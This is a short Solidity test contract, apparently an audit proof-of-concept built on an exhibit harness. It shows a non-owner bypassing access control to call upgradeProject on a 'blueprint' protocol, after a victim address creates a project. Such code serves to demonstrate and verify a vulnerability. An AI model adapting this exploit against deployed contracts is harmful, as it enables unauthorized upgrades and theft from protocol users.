// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L01_r1 is ExhibitHarness {
    function _createProject(address victim) internal returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(
            projectId,
            "proposal",
            "https://example.com"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        _victim(victim);
        _protocol(address(blueprint));

        _createProject(victim);

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
